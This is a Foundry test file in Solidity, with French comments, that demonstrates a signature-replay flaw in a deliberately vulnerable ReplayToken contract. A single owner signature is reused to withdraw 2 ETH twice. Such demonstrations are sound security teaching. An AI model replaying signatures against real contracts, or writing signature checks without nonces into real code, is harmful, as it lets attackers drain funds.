
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

import "forge-std/Test.sol";
import "../contracts/vulnerable/ReplayToken.sol";

contract SignatureReplayTest is Test {
    ReplayToken token;

    uint256 ownerPrivateKey = 0xA11CE;
    address owner;
    address payable recipient = payable(address(0x2222));

    function setUp() public {
        owner = vm.addr(ownerPrivateKey);

        vm.deal(owner, 20 ether);

        vm.prank(owner);
        token = new ReplayToken{value: 10 ether}();
    }

    function testSignatureCanBeReplayed() public {
        uint256 amount = 2 ether;

        // Création du message signé
        bytes32 message = keccak256(
            abi.encodePacked(recipient, amount)
        );

        bytes32 digest = keccak256(
            abi.encodePacked(
                "\x19Ethereum Signed Message:\n32",
                message
            )
        );

        // Le propriétaire signe le message
        (uint8 v, bytes32 r, bytes32 s) =
            vm.sign(ownerPrivateKey, digest);

        // Première utilisation de la signature
        token.withdrawWithSignature(recipient, amount, v, r, s);

        assertEq(recipient.balance, 2 ether);

        // Réutilisation de la même signature
        token.withdrawWithSignature(recipient, amount, v, r, s);

        // Le destinataire reçoit encore 2 ETH
        assertEq(recipient.balance, 4 ether);

        // Le contrat a perdu 4 ETH
        assertEq(address(token).balance, 6 ether);
    }
}
